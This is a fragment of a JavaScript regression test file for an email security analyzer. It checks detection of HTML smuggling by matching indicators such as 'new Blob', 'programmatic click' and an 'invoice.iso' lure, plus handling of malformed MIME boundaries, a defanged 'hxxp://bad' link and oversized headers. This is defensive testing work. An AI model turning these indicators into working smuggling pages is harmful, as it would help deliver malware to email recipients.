  ok('eml: HTML smuggling described with evidence', sm && /assembles a file in the browser/.test(sm.message) && /invoice\.iso/.test(sm.message) && /new Blob/.test(sm.message) && /programmatic click/.test(sm.message), sm && sm.message);
  ok('eml: HTML attachment flagged once', e.findings.filter((f) => /pay\.html/.test(f.message)).length === 1, JSON.stringify(e.findings.filter((f) => /pay\.html/.test(f.message))));
  const rep = await run('eml_parse', good);
  ok('eml report: findings before details', rep.indexOf('Findings') < rep.indexOf('Authentication') && rep.indexOf('Findings') < rep.indexOf('All headers'));
  // broken first boundary: warn and recover the part
  const broken = EML.parseEml(enc(msg('--XX' + B)));
  ok('eml: malformed boundary warned', broken.warnings.some((w) => /malformed boundary line "--XX/.test(w)), broken.warnings.join(' | '));
  ok('eml: body part behind the malformed boundary recovered', broken.texts.some((t) => /hxxp:\/\/bad/.test(t.text)), JSON.stringify(broken.texts.map((t) => t.path)));
  const huge = EML.parseEml(enc('Subject: ' + 'A'.repeat(2000000) + '\r\nFrom: x@y.example\r\n\r\nbody'));
  ok('eml: 2 MB header line warned', huge.warnings.some((w) => /header line of 2000009 characters/.test(w)), huge.warnings.join(' | '));
}

console.log(`\nanalyzerRegressions.test.mjs: ${pass} passed, ${fail} failed`);
process.exit(fail ? 1 : 0);
